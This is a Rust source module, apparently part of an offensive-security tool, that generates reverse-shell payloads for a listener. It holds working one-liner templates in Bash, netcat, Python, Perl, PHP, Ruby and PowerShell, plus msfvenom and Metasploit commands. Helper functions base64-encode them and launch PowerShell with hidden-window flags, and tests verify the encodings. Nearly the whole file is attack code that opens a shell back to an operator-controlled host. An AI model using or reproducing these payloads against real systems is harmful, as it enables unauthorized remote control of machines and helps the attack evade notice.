//! Reverse shell payload presets and generation.

use base64::Engine;

use crate::util::{color, paint};

/// Target OS filter used when printing payloads.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TargetOs {
    /// Linux payloads only.
    Linux,
    /// Windows payloads only.
    Windows,
    /// Both Linux and Windows payloads.
    Both,
}

impl TargetOs {
    /// Parse user input (`linux`, `windows`, `both`, `*`).
    pub fn parse(input: &str) -> Option<Self> {
        match input.trim().to_ascii_lowercase().as_str() {
            "linux" | "l" | "unix" => Some(TargetOs::Linux),
            "windows" | "w" => Some(TargetOs::Windows),
            "both" | "*" | "all" => Some(TargetOs::Both),
            _ => None,
        }
    }
}

/// One address the payload should point at.
#[derive(Debug, Clone)]
pub struct PayloadEndpoint {
    /// IP or hostname.
    pub ip: String,
    /// Port number.
    pub port: u16,
    /// Interface label (or "JUMP").
    pub name: Option<String>,
    /// True when the endpoint is a jump host.
    pub is_jump: bool,
}

/// Preset payload templates (format placeholders `{}` `{}` for ip and port).
pub mod presets {
    /// Bash TCP.
    pub const BASH: &str = "(bash >& /dev/tcp/{}/{} 0>&1) &";
    /// Netcat with a named pipe.
    pub const NC_FIFO: &str =
        "(rm /tmp/_;mkfifo /tmp/_;cat /tmp/_|sh 2>&1|nc {} {} >/tmp/_) >/dev/null 2>&1 &";
    /// Python 3.
    pub const PYTHON3: &str = "(python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{}\",{}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\"])') >/dev/null 2>&1 &";
    /// Perl.
    pub const PERL: &str = "(perl -e 'use Socket;$i=\"{}\";$p={};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh\");}};') >/dev/null 2>&1 &";
    /// PHP.
    pub const PHP: &str =
        "(php -r '$sock=fsockopen(\"{}\",{});exec(\"/bin/sh <&3 >&3 2>&3\");') >/dev/null 2>&1 &";
    /// Ruby.
    pub const RUBY: &str = "(ruby -rsocket -e 'c=TCPSocket.new(\"{}\",{});$stdin.reopen(c);$stdout.reopen(c);$stderr.reopen(c);exec \"/bin/sh\"') >/dev/null 2>&1 &";
    /// Msfvenom ELF (runs on the operator machine, printed raw).
    pub const MSFVENOM_ELF: &str =
        "msfvenom -p linux/x64/shell_reverse_tcp LHOST={} LPORT={} -f elf -o shell.elf";
    /// Msfvenom EXE (runs on the operator machine, printed raw).
    pub const MSFVENOM_EXE: &str =
        "msfvenom -p windows/x64/shell_reverse_tcp LHOST={} LPORT={} -f exe -o shell.exe";
    /// PowerShell reverse shell.
    pub const POWERSHELL: &str = "$client = New-Object System.Net.Sockets.TCPClient(\"{}\",{});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()";
}

/// Format a preset with ip and port, handling escaped braces in the Perl template.
fn format_preset(template: &str, ip: &str, port: u16) -> String {
    // Templates contain `{{`/`}}` escaped braces (Python format style). Replace
    // the two `{}` placeholders in order, then unescape doubled braces.
    let mut result = String::with_capacity(template.len() + ip.len());
    let mut ip_used = false;
    let mut chars = template.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '{' {
            if chars.peek() == Some(&'{') {
                chars.next();
                result.push('{');
            } else if chars.peek() == Some(&'}') {
                chars.next();
                if ip_used {
                    result.push_str(&port.to_string());
                } else {
                    result.push_str(ip);
                    ip_used = true;
                }
            } else {
                result.push(c);
            }
        } else if c == '}' {
            if chars.peek() == Some(&'}') {
                chars.next();
                result.push('}');
            } else {
                result.push(c);
            }
        } else {
            result.push(c);
        }
    }
    result
}

/// Build the base64-wrapped oneliner used for target-side payloads.
pub fn oneliner(template: &str, shell: &str, ip: &str, port: u16) -> String {
    let payload = format_preset(template, ip, port);
    let encoded = base64::engine::general_purpose::STANDARD.encode(payload.as_bytes());
    format!("printf {}|base64 -d|{}", encoded, shell)
}

/// Build the PowerShell payload with UTF-16LE base64 and the required flags.
pub fn powershell_payload(ip: &str, port: u16) -> String {
    let script = format_preset(presets::POWERSHELL, ip, port);
    let utf16: Vec<u8> = script
        .encode_utf16()
        .flat_map(|u| u.to_le_bytes())
        .collect();
    let encoded = base64::engine::general_purpose::STANDARD.encode(utf16);
    format!("cmd /c powershell -nop -w hidden -e {}", encoded)
}

/// Build the payload block for one endpoint.
pub fn payload_blocks(ip: &str, port: u16, target_os: TargetOs) -> Vec<(String, String)> {
    let mut blocks = Vec::new();
    if matches!(target_os, TargetOs::Linux | TargetOs::Both) {
        blocks.push((
            "Bash TCP".to_string(),
            oneliner(presets::BASH, "bash", ip, port),
        ));
        blocks.push((
            "Netcat + named pipe".to_string(),
            oneliner(presets::NC_FIFO, "sh", ip, port),
        ));
        blocks.push((
            "Python3".to_string(),
            oneliner(presets::PYTHON3, "sh", ip, port),
        ));
        blocks.push(("Perl".to_string(), oneliner(presets::PERL, "sh", ip, port)));
        blocks.push(("PHP".to_string(), oneliner(presets::PHP, "sh", ip, port)));
        blocks.push(("Ruby".to_string(), oneliner(presets::RUBY, "sh", ip, port)));
        blocks.push((
            "Msfvenom ELF".to_string(),
            format_preset(presets::MSFVENOM_ELF, ip, port),
        ));
    }
    if matches!(target_os, TargetOs::Windows | TargetOs::Both) {
        blocks.push(("Powershell".to_string(), powershell_payload(ip, port)));
        blocks.push((
            "Msfvenom EXE".to_string(),
            format_preset(presets::MSFVENOM_EXE, ip, port),
        ));
    }
    blocks.push((
        "Metasploit".to_string(),
        [
            "set PAYLOAD generic/shell_reverse_tcp".to_string(),
            format!("set LHOST {}", ip),
            format!("set LPORT {}", port),
            "set DisablePayloadHandler true".to_string(),
        ]
        .join("\n"),
    ));
    blocks
}

/// Render full payload text for a listener bound to `host:port`.
///
/// `interface_filter` narrows payloads to a named interface (as `payloads <name>`).
pub fn render_payloads(
    listener_label: &str,
    host: &str,
    port: u16,
    jump: &[String],
    pairs: &[(String, String)],
    target_os: TargetOs,
    interface_filter: Option<&str>,
) -> String {
    let name_of_ip = |ip: &str| -> Option<String> {
        pairs
            .iter()
            .find(|(_, addr)| addr == ip)
            .map(|(name, _)| name.clone())
    };
    let mut endpoints: Vec<PayloadEndpoint> = Vec::new();
    if host == "0.0.0.0" {
        for (_, ip) in pairs {
            endpoints.push(PayloadEndpoint {
                ip: ip.clone(),
                port,
                name: name_of_ip(ip),
                is_jump: false,
            });
        }
    } else {
        endpoints.push(PayloadEndpoint {
            ip: host.to_string(),
            port,
            name: name_of_ip(host),
            is_jump: false,
        });
    }
    let mut jump_endpoints = Vec::new();
    for entry in jump {
        if let Some((jhost, jport)) = entry.rsplit_once(':') {
            if let Ok(p) = jport.parse::<u16>() {
                jump_endpoints.push(PayloadEndpoint {
                    ip: jhost.to_string(),
                    port: p,
                    name: Some("JUMP".to_string()),
                    is_jump: true,
                });
                continue;
            }
        }
        jump_endpoints.push(PayloadEndpoint {
            ip: entry.clone(),
            port,
            name: Some("JUMP".to_string()),
            is_jump: true,
        });
    }
    jump_endpoints.append(&mut endpoints);
    endpoints = jump_endpoints;

    let mut output: Vec<String> = Vec::new();
    output.push(paint(listener_label, color::MAGENTA));
    output.push(String::new());
    let mut interface_count = 0usize;
    for endpoint in endpoints {
        if !endpoint.is_jump {
            if let Some(filter) = interface_filter {
                if endpoint.name.as_deref() != Some(filter) {
                    continue;
                }
            }
        }
        interface_count += 1;
        let label = if endpoint.is_jump {
            paint("JUMP", color::RED)
        } else {
            paint(endpoint.name.as_deref().unwrap_or(""), color::GREEN)
        };
        output.push(format!(
            "->  {} -> {}:{}",
            label,
            paint(&endpoint.ip, color::CYAN),
            paint(&endpoint.port.to_string(), color::ORANGE)
        ));
        output.push(String::new());
        let blocks = payload_blocks(&endpoint.ip, endpoint.port, target_os);
        for (index, (title, body)) in blocks.iter().enumerate() {
            if index > 0 {
                output.push(String::new());
            }
            output.push(paint(title, "\x1b[4m"));
            output.push(body.clone());
        }
        output.push(String::new());
    }
    output.push("-".repeat(80));
    if interface_count == 0 {
        return String::new();
    }
    output.join("\n") + "\n"
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn bash_oneliner_is_base64_wrapped() {
        let line = oneliner(presets::BASH, "bash", "10.0.0.5", 4444);
        assert!(line.starts_with("printf "));
        assert!(line.ends_with("|base64 -d|bash"));
        let encoded = line
            .strip_prefix("printf ")
            .and_then(|s| s.split_once("|base64 -d|"))
            .map(|(b, _)| b)
            .expect("prefix");
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(encoded)
            .expect("base64");
        assert_eq!(
            String::from_utf8(decoded).expect("utf8"),
            "(bash >& /dev/tcp/10.0.0.5/4444 0>&1) &"
        );
    }

    #[test]
    fn perl_template_braces_are_unescaped() {
        let payload = format_preset(presets::PERL, "1.2.3.4", 5555);
        assert!(payload.contains("if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN"));
        assert!(!payload.contains("{{"));
        assert!(payload.contains("$p=5555;"));
        assert!(payload.contains("$i=\"1.2.3.4\";"));
    }

    #[test]
    fn powershell_uses_flags_and_utf16le() {
        let payload = powershell_payload("10.0.0.1", 4444);
        let prefix = "cmd /c powershell -nop -w hidden -e ";
        assert!(payload.starts_with(prefix));
        let encoded = payload.strip_prefix(prefix).expect("prefix");
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(encoded)
            .expect("base64");
        assert_eq!(decoded.len() % 2, 0);
        let utf16: Vec<u16> = decoded
            .as_chunks::<2>()
            .0
            .iter()
            .map(|c| u16::from_le_bytes(*c))
            .collect();
        let text = String::from_utf16(&utf16).expect("utf16");
        assert!(text.contains("TCPClient(\"10.0.0.1\",4444)"));
    }

    #[test]
    fn target_filters_select_blocks() {
        let linux = payload_blocks("1.2.3.4", 4444, TargetOs::Linux);
        assert!(linux.iter().any(|(t, _)| t == "Bash TCP"));
        assert!(!linux.iter().any(|(t, _)| t == "Powershell"));
        let windows = payload_blocks("1.2.3.4", 4444, TargetOs::Windows);
        assert!(!windows.iter().any(|(t, _)| t == "Bash TCP"));
        assert!(windows.iter().any(|(t, _)| t == "Powershell"));
        assert!(windows.iter().any(|(t, _)| t == "Metasploit"));
    }

    #[test]
    fn msfvenom_is_printed_raw() {
        let blocks = payload_blocks("1.2.3.4", 4444, TargetOs::Linux);
        let (_, elf) = blocks
            .iter()
            .find(|(t, _)| t == "Msfvenom ELF")
            .expect("elf");
        assert_eq!(
            elf,
            "msfvenom -p linux/x64/shell_reverse_tcp LHOST=1.2.3.4 LPORT=4444 -f elf -o shell.elf"
        );
    }
}
